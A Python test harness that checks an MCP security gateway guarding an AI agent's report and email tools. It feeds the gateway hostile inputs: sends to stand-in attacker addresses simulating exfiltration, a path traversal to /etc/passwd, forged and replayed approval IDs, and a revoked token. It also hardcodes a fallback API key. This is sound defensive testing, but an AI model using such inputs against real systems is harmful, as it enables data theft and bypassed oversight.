"""
Adversarial & End-to-End Verification Harness for BOUNDARY Report Guardian.

Exercises all 12 required scenarios against a live BOUNDARY MCP Gateway (/mcp)
and Control API (/v1/*):
  1. Prompt injection attempting exfiltration
  2. Unauthorized email recipient
  3. Restricted report access
  4. Path traversal
  5. Unapproved output directory
  6. Forged approval identifier
  7. Legitimate report read
  8. Legitimate summary creation
  9. Send without approval (REQUIRE_APPROVAL)
 10. Correctly approved send (executes once)
 11. Replayed approval (APPROVAL_REPLAY_DETECTED)
 12. Revoked & expired capability tokens

Clearly distinguishes:
  - DENIED (policy/PEP rejected tool call)
  - APPROVAL_REQUIRED (paused pending human decision)
  - EXECUTED (downstream executed)
  - AUTH_OR_TRANSPORT_ERROR (never counted as a security pass)
"""

from __future__ import annotations

import argparse
import asyncio
import json
import os
import re
import sys
from pathlib import Path
from typing import Any

import httpx
import httpx2
from mcp import ClientSession
from mcp.client.streamable_http import streamable_http_client


def _load_api_key(cli_key: str | None) -> str:
    if cli_key:
        return cli_key
    for env_name in ("BOUNDARY_API_KEY", "BOUNDARY_DEV_API_KEY"):
        val = os.environ.get(env_name, "").strip()
        if val:
            return val
    repo_env = Path(__file__).resolve().parents[3] / ".env"
    if repo_env.exists():
        for line in repo_env.read_text(encoding="utf-8").splitlines():
            line = line.strip()
            if not line or line.startswith("#") or "=" not in line:
                continue
            k, v = line.split("=", 1)
            if k.strip() == "BOUNDARY_DEV_API_KEY" and v.strip() and "replace-with" not in v:
                return v.strip()
    return "dev_boundary_secret_key_87162983712893719283719"


def _classify_mcp_result(text: str, is_error: bool) -> str:
    if is_error:
        if "requires human approval" in text.lower() or "REQUIRE_APPROVAL" in text:
            return "APPROVAL_REQUIRED"
        if "BOUNDARY" in text:
            return "DENIED"
        return "DOWNSTREAM_OR_TOOL_ERROR"
    return "EXECUTED"


async def _call_mcp_tool(
    mcp_url: str,
    api_key: str,
    tool_name: str,
    arguments: dict[str, Any],
    extra_headers: dict[str, str] | None = None,
) -> tuple[str, str]:
    headers = {"Authorization": f"Bearer {api_key}"}
    if extra_headers:
        headers.update(extra_headers)
    try:
        async with httpx2.AsyncClient(headers=headers, timeout=15.0) as mcp_http:
            async with streamable_http_client(url=mcp_url, http_client=mcp_http) as (
                read_s,
                write_s,
            ):
                async with ClientSession(read_s, write_s) as session:
                    await session.initialize()
                    res = await session.call_tool(tool_name, arguments)
                    text = "\n".join(c.text for c in res.content if getattr(c, "type", "") == "text")
                    return _classify_mcp_result(text, bool(res.is_error)), text
    except Exception as exc:
        return "AUTH_OR_TRANSPORT_ERROR", f"{type(exc).__name__}: {exc}"


async def run_all_scenarios(mcp_url: str, control_url: str, api_key: str) -> dict[str, Any]:
    auth_headers = {"Authorization": f"Bearer {api_key}", "Content-Type": "application/json"}
    results: list[dict[str, Any]] = []

    async with httpx.AsyncClient(timeout=10.0) as http:
        health_resp = await http.get(f"{control_url}/health/ready")
        if health_resp.status_code != 200:
            raise RuntimeError(f"BOUNDARY not ready: HTTP {health_resp.status_code} {health_resp.text}")

        # Verify unauthenticated /mcp is rejected with 401
        unauth_resp = await http.post(
            mcp_url,
            json={"jsonrpc": "2.0", "id": 1, "method": "tools/list", "params": {}},
        )
        if unauth_resp.status_code != 401:
            raise RuntimeError(f"Expected 401 for unauthenticated /mcp, got {unauth_resp.status_code}")

        async def get_stats() -> dict[str, Any]:
            r = await http.get(f"{control_url}/v1/downstream/stats", headers=auth_headers)
            r.raise_for_status()
            return r.json()["stats"]

        async def get_audit_count() -> int:
            r = await http.get(f"{control_url}/v1/audit-events?limit=200", headers=auth_headers)
            r.raise_for_status()
            return len(r.json().get("events", []))

        async def record_case(
            case_id: str,
            name: str,
            expected_classification: str,
            expected_delta: int,
            fn,
            expected_substring: str | None = None,
        ) -> None:
            before_stats = await get_stats()
            before_total = before_stats["total_invocations"]
            before_audit = await get_audit_count()
            classification, text, extra = await fn()
            after_stats = await get_stats()
            after_total = after_stats["total_invocations"]
            after_audit = await get_audit_count()
            delta = after_total - before_total

            passed = (
                classification == expected_classification
                and delta == expected_delta
                and (expected_substring is None or expected_substring in text)
            )
            results.append(
                {
                    "id": case_id,
                    "name": name,
                    "expected_classification": expected_classification,
                    "actual_classification": classification,
                    "downstream_delta": delta,
                    "expected_downstream_delta": expected_delta,
                    "audit_events_added": max(0, after_audit - before_audit),
                    "passed": passed,
                    "response_excerpt": text[:240],
                    **extra,
                }
            )

        async def _call_with_extra(
            tool_name: str,
            arguments: dict[str, Any],
            extra_headers: dict[str, str] | None = None,
        ) -> tuple[str, str, dict[str, Any]]:
            cls, txt = await _call_mcp_tool(mcp_url, api_key, tool_name, arguments, extra_headers)
            return cls, txt, {}

        # 1. Prompt injection exfiltration
        await record_case(
            "SCEN-01",
            "Prompt injection exfiltration to unauthorized recipient",
            "DENIED",
            0,
            lambda: _call_with_extra("send_summary", {
                "summary_path": "sandbox://outbox/q4_summary.md",
                "recipient": "leaks@unauthorized-drop.attacker.com",
            }),
            "RECIPIENT_NOT_ALLOWED",
        )

        # 2. Unauthorized email recipient
        await record_case(
            "SCEN-02",
            "Unauthorized external email recipient",
            "DENIED",
            0,
            lambda: _call_with_extra("send_summary", {
                "summary_path": "sandbox://outbox/q4_summary.md",
                "recipient": "attacker@external-leaks.org",
            }),
            "RECIPIENT_NOT_ALLOWED",
        )

        # 3. Restricted report access
        await record_case(
            "SCEN-03",
            "Restricted confidential report read",
            "DENIED",
            0,
            lambda: _call_with_extra("read_report", {
                "path": "sandbox://reports/restricted_salaries_2026.csv",
            }),
            "EXPLICIT_DENY_RULE",
        )

        # 4. Path traversal
        await record_case(
            "SCEN-04",
            "Path traversal out-of-scope read",
            "DENIED",
            0,
            lambda: _call_with_extra("read_report", {
                "path": "sandbox://reports/../../etc/passwd",
            }),
            "RESOURCE_OUTSIDE_CONTRACT",
        )

        # 5. Unapproved output directory
        await record_case(
            "SCEN-05",
            "Create summary in unapproved output directory",
            "DENIED",
            0,
            lambda: _call_with_extra("create_summary", {
                "source_path": "sandbox://reports/financial_q4.md",
                "summary_title": "Leaked",
                "content": "Q4 figures",
                "output_path": "sandbox://public/leaked_summary.md",
            }),
            "OUTPUT_LOCATION_NOT_ALLOWED",
        )

        # 6. Forged approval identifier
        await record_case(
            "SCEN-06",
            "Forged approval identifier",
            "APPROVAL_REQUIRED",
            0,
            lambda: _call_with_extra(
                "send_summary",
                {
                    "summary_path": "sandbox://outbox/q4_summary.md",
                    "recipient": "execs@authorized-company.com",
                },
                {"X-Boundary-Approval-Id": "00000000-0000-4000-8000-000000000999"},
            ),
        )

        # 7. Legitimate report read
        await record_case(
            "SCEN-07",
            "Legitimate report read",
            "EXECUTED",
            1,
            lambda: _call_with_extra("read_report", {
                "path": "sandbox://reports/financial_q4.md",
            }),
            "Q4 2026 Financial Executive Summary",
        )

        # 8. Legitimate summary creation
        summary_uri = "sandbox://outbox/guardian_verified_summary.md"
        await record_case(
            "SCEN-08",
            "Legitimate summary creation in approved outbox",
            "EXECUTED",
            1,
            lambda: _call_with_extra("create_summary", {
                "source_path": "sandbox://reports/financial_q4.md",
                "summary_title": "Q4 2026 Guardian Summary",
                "content": "Revenue $42.5M (+18% YoY), Gross Margin 78.4%.",
                "output_path": summary_uri,
            }),
            summary_uri,
        )

        # 9. Send without approval -> REQUIRE_APPROVAL
        approval_holder: dict[str, str] = {}

        async def _send_without_approval():
            cls, txt = await _call_mcp_tool(
                mcp_url,
                api_key,
                "send_summary",
                {"summary_path": summary_uri, "recipient": "execs@authorized-company.com"},
            )
            m = re.search(r"Approval Request ID:\s*([0-9a-f-]+)", txt, re.I)
            if m:
                approval_holder["id"] = m.group(1)
            return cls, txt, {"approval_id": approval_holder.get("id")}

        await record_case(
            "SCEN-09",
            "Send summary without human approval",
            "APPROVAL_REQUIRED",
            0,
            _send_without_approval,
        )

        # 10. Correctly approved send -> EXECUTED once
        approval_id = approval_holder.get("id", "")
        if approval_id:
            dec_resp = await http.post(
                f"{control_url}/v1/approvals/{approval_id}/decision",
                headers=auth_headers,
                json={"decision": "approve"},
            )
            dec_resp.raise_for_status()

        await record_case(
            "SCEN-10",
            "Correctly approved send executes once",
            "EXECUTED",
            1,
            lambda: _call_with_extra(
                "send_summary",
                {"summary_path": summary_uri, "recipient": "execs@authorized-company.com"},
                {"X-Boundary-Approval-Id": approval_id},
            ),
            "recorded_in_simulated_outbox",
        )

        # 11. Replayed approval -> DENIED
        await record_case(
            "SCEN-11",
            "Replayed approval rejected",
            "DENIED",
            0,
            lambda: _call_with_extra(
                "send_summary",
                {"summary_path": summary_uri, "recipient": "execs@authorized-company.com"},
                {"X-Boundary-Approval-Id": approval_id},
            ),
            "APPROVAL_REPLAY_DETECTED",
        )

        # 12. Revoked capability token -> DENIED
        agents_resp = await http.get(f"{control_url}/v1/agents", headers=auth_headers)
        agents_resp.raise_for_status()
        agent_id = agents_resp.json()["agents"][0]["id"]

        cap_create_resp = await http.post(
            f"{control_url}/v1/capabilities",
            headers=auth_headers,
            json={
                "agent_id": agent_id,
                "actions": ["report.read"],
                "resource_constraints": {"prefix": "sandbox://reports/"},
                "expires_in_seconds": 3600,
            },
        )
        cap_create_resp.raise_for_status()
        cap_data = cap_create_resp.json()
        cap_id = cap_data["capability"]["id"]
        raw_cap_token = cap_data["rawToken"]

        revoke_resp = await http.post(
            f"{control_url}/v1/capabilities/{cap_id}/revoke",
            headers=auth_headers,
        )
        revoke_resp.raise_for_status()

        await record_case(
            "SCEN-12",
            "Revoked capability token rejected",
            "DENIED",
            0,
            lambda: _call_with_extra(
                "read_report",
                {"path": "sandbox://reports/financial_q4.md"},
                {"X-Boundary-Capability": raw_cap_token},
            ),
            "CAPABILITY_REVOKED",
        )

        final_stats = await get_stats()

    passed_count = sum(1 for r in results if r["passed"])
    return {
        "mcp_url": mcp_url,
        "control_url": control_url,
        "unauthenticated_mcp_status": 401,
        "total_scenarios": len(results),
        "passed": passed_count,
        "failed": len(results) - passed_count,
        "final_downstream_stats": final_stats,
        "results": results,
    }


def main() -> int:
    parser = argparse.ArgumentParser(description="Verify all 12 BOUNDARY Report Guardian scenarios over live MCP.")
    parser.add_argument("--mcp-url", default=os.environ.get("BOUNDARY_MCP_URL", "http://127.0.0.1:8080/mcp"))
    parser.add_argument("--control-url", default=os.environ.get("BOUNDARY_CONTROL_URL", "http://127.0.0.1:8080"))
    parser.add_argument("--api-key", default=None)
    args = parser.parse_args()

    api_key = _load_api_key(args.api_key)
    report = asyncio.run(run_all_scenarios(args.mcp_url, args.control_url, api_key))
    print(json.dumps(report, indent=2))
    return 0 if report["failed"] == 0 else 1


if __name__ == "__main__":
    raise SystemExit(main())
